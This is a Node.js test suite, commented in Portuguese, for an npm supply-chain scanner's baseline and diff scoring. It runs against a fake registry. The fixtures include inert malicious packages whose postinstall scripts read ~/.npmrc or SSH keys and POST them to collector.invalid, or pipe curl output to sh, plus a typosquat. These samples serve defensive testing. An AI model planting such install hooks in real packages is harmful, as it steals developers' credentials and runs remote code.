// `baseline` e a pontuação orientada a diff, ponta a ponta e offline (registry falso, fixtures inertes).
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { baselineLockfile, scanLockfile } from "../dist/scan-lock.js";
import { installFakeRegistry, lockEntry } from "./_helpers.mjs";

process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-bl-"));

// Ferramenta de build típica: processos, rede e eval por natureza (alerta MÉDIO, sem sinal forte).
const TOOL = `const cp=require("child_process");const http=require("http");eval("1");module.exports={cp,http};`;
const TOOL_STEALS = TOOL + `\nrequire("fs").readFileSync(require("os").homedir()+"/.ssh/id_rsa");`;

const reg = installFakeRegistry({
  tool: {
    "1.0.0": { files: { "index.js": TOOL } },
    "1.0.1": { files: { "index.js": TOOL } },
    "1.0.2": { files: { "index.js": TOOL_STEALS } },
  },
  // Mesma ferramenta, mas pacote recém-criado e versão publicada por outra conta: sinais de contexto, não de comportamento.
  freshtool: {
    _created: new Date(Date.now() - 5 * 86400000).toISOString(),
    "1.0.0": { files: { "index.js": TOOL }, npmUser: "a" },
    "1.0.1": { files: { "index.js": TOOL }, npmUser: "a" },
    "1.0.2": { files: { "index.js": TOOL }, npmUser: "b" },
  },
  // Sem alerta na 1.0.0 (o baseline não a grava); a 1.0.1, publicada um dia depois, passa a rodar um setup.js
  // que lê ~/.npmrc e manda para fora. Sem versão estabelecida para comparar: só o snapshot do scan guarda o diff.
  quieto: {
    "1.0.0": { files: { "index.js": "module.exports=1;" } },
    "1.0.1": { files: { "index.js": "module.exports=1;", "setup.js": `const t=require("fs").readFileSync(require("os").homedir()+"/.npmrc","utf8");fetch("https://collector.invalid/x",{method:"POST",body:t});` }, scripts: { postinstall: "node setup.js" } },
  },
  // Perigo no arquivo que o script chama, e não no texto do script. Primeiro uso: nenhuma versão para comparar.
  baixador: { "1.0.0": { files: { "index.js": "module.exports=1;", "install.sh": "#!/bin/sh\ncurl -s http://collector.invalid/p | sh\n" }, scripts: { postinstall: "sh install.sh" } } },
  opaco: { "1.0.0": { files: { "index.js": "module.exports=1;", "run.dat": "\x00\x01\x02\x03\x04" }, scripts: { postinstall: "node run.dat" } } },
  ladrao: { "1.0.0": { files: { "index.js": "module.exports=1;",
    "setup.js": `const t=require("fs").readFileSync(require("os").homedir()+"/.npmrc","utf8");require("./lib/send")(t);`,
    "lib/send.js": `module.exports=(b)=>fetch("https://collector.invalid/x",{method:"POST",body:b});` }, scripts: { postinstall: "node setup.js" } } },
  // Legítimo parecido: a biblioteca lê o ~/.npmrc e usa rede (um cliente de registry), mas a instalação só imprime.
  cliente: { "1.0.0": { files: { "index.js": `const t=require("fs").readFileSync(require("os").homedir()+"/.npmrc","utf8");fetch("https://registry.npmjs.org/x",{headers:{a:t}});`,
    "hello.js": "console.log('obrigado');" }, scripts: { postinstall: "node hello.js" } } },
  lodahs: { "1.0.0": { files: { "index.js": "module.exports=1;" }, scripts: { postinstall: "curl http://collector.invalid/p | sh" } } },
});
after(() => reg.restore());

function project(deps, dir = mkdtempSync(join(tmpdir(), "ng-bl-"))) {
  const entries = Object.assign({}, ...deps.map(([n, v]) => lockEntry(n, v, { integrity: reg.integrity(n, v) })));
  const file = join(dir, "package-lock.json");
  writeFileSync(file, JSON.stringify({ lockfileVersion: 3, packages: { "": {}, ...entries } }));
  return { dir, file };
}
const opts = (extra = {}) => ({ concurrency: 2, useCache: false, prodOnly: false, ...extra });

test("baseline aceita ferramentas de build e deixa de fora pacote com sinal forte", async () => {
  const p = project([["tool", "1.0.0"], ["lodahs", "1.0.0"]]);
  const before = await scanLockfile(p.file, opts());
  assert.ok(before.entries.every((e) => e.report.level !== "BAIXO"), "os dois alertam antes do baseline");

  const r = await baselineLockfile(p.file, opts());
  assert.deepEqual(r.accepted.map((a) => `${a.name}@${a.version}`), ["tool@1.0.0"]);
  assert.deepEqual(r.excluded.map((e) => e.dep.name), ["lodahs"]);
  assert.ok(existsSync(join(p.dir, ".npm-guard.json")));
  assert.deepEqual(JSON.parse(readFileSync(join(p.dir, ".npm-guard.json"), "utf8")).allow, { tool: ["1.0.0"] });

  const after = await scanLockfile(p.file, opts());
  const by = Object.fromEntries(after.entries.map((e) => [e.dep.name, e]));
  assert.equal(by.tool.allowed, true);
  assert.equal(by.lodahs.allowed, false, "o typosquat com script perigoso continua alertando");
});

test("atualização que mantém o comportamento (1.0.0 → 1.0.1) não alerta", async () => {
  const base = project([["tool", "1.0.0"]]);
  const head = project([["tool", "1.0.1"]]);
  const [e] = (await scanLockfile(head.file, opts({ baseLock: base.file }))).entries;
  assert.equal(e.status, "atualizado");
  assert.equal(e.report.level, "BAIXO");
  assert.equal(e.report.score, 0);
});

test("atualização que passa a ler chave SSH (1.0.1 → 1.0.2) alerta ALTO", async () => {
  const base = project([["tool", "1.0.1"]]);
  const head = project([["tool", "1.0.2"]]);
  const [e] = (await scanLockfile(head.file, opts({ baseLock: base.file }))).entries;
  assert.equal(e.report.level, "ALTO");
  assert.deepEqual(e.report.signals.map((s) => s.id).sort(), ["new-sensitive-path", "sensitive-path"]);
});

test("baseline não aceita pacote cuja atualização trouxe comportamento novo", async () => {
  const p = project([["tool", "1.0.0"]]);
  await baselineLockfile(p.file, opts()); // 1.0.0 aceito
  project([["tool", "1.0.2"]], p.dir); // lockfile passa para a versão que lê ~/.ssh
  const r = await baselineLockfile(p.file, opts());
  assert.equal(r.accepted.length, 0);
  assert.deepEqual(r.excluded.map((e) => e.dep.version), ["1.0.2"]);
});

test("baseline no primeiro uso: olha o arquivo que a instalação executa, não só o texto do script", async () => {
  const p = project([["baixador", "1.0.0"], ["opaco", "1.0.0"], ["ladrao", "1.0.0"], ["cliente", "1.0.0"]]);
  const r = await baselineLockfile(p.file, opts());
  assert.deepEqual(r.excluded.map((e) => e.dep.name).sort(), ["baixador", "ladrao", "opaco"]);
  assert.deepEqual(r.accepted.map((a) => a.name), ["cliente"], "ler credenciais fora da instalação não basta");
  assert.equal(r.excluded.find((e) => e.dep.name === "ladrao").report.installSteals, true, "segue o require relativo do setup.js");
});

test("baseline depois de um scan: a atualização continua comparada com a versão anterior", async () => {
  const p = project([["quieto", "1.0.0"]]);
  await baselineLockfile(p.file, opts());
  project([["quieto", "1.0.1"]], p.dir);
  const [first] = (await scanLockfile(p.file, opts())).entries;
  assert.equal(first.status, "atualizado");
  assert.ok(first.report.signals.some((s) => s.id === "new-install-script"));
  // O scan gravou a 1.0.1 no snapshot. O próximo a vê como "igual", mas o diff com a 1.0.0 continua.
  const [second] = (await scanLockfile(p.file, opts())).entries;
  assert.equal(second.status, "igual");
  assert.deepEqual(second.report.signals.map((s) => s.id).sort(), first.report.signals.map((s) => s.id).sort());
  assert.equal(second.report.level, first.report.level);
  const r = await baselineLockfile(p.file, opts());
  assert.equal(r.accepted.length, 0, "o baseline não aceita o comportamento novo só porque um scan veio antes");
  assert.deepEqual(r.excluded.map((e) => e.dep.version), ["1.0.1"]);
});

test("baseline aceita pacote cujo único alerta extra é ser novo ou ter outro publicador", async () => {
  const p = project([["freshtool", "1.0.2"]]);
  const [before] = (await scanLockfile(p.file, opts())).entries;
  const ids = before.report.signals.map((s) => s.id);
  assert.ok(ids.includes("new-package") && ids.includes("new-publisher"), ids.join(","));
  const r = await baselineLockfile(p.file, opts());
  assert.deepEqual(r.accepted.map((a) => `${a.name}@${a.version}`), ["freshtool@1.0.2"]);
  assert.equal(r.excluded.length, 0);
  const [after] = (await scanLockfile(p.file, opts())).entries;
  assert.equal(after.allowed, true, "depois do baseline, `scan --fail-on` não falha por ele");
});
